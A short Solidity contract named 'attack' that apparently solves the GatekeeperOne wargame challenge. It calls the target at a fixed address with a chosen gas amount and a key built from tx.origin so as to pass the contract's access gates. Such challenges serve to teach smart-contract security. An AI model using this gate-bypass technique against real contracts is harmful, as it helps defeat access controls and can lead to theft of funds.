pragma solidity ^0.8.0;
import "./a.sol";
contract attack{
    address ad;
    GatekeeperOne a;
    constructor(){
        
        a=GatekeeperOne(0x8D2726c094855ccF729bc567195b95f5ABA84847);
       

    }
    function attack_a(uint gasAmount) public{
        a.enter{gas: gasAmount} (bytes8(uint64(uint16(uint160(tx.origin))) + 2**32));
        }
    }

 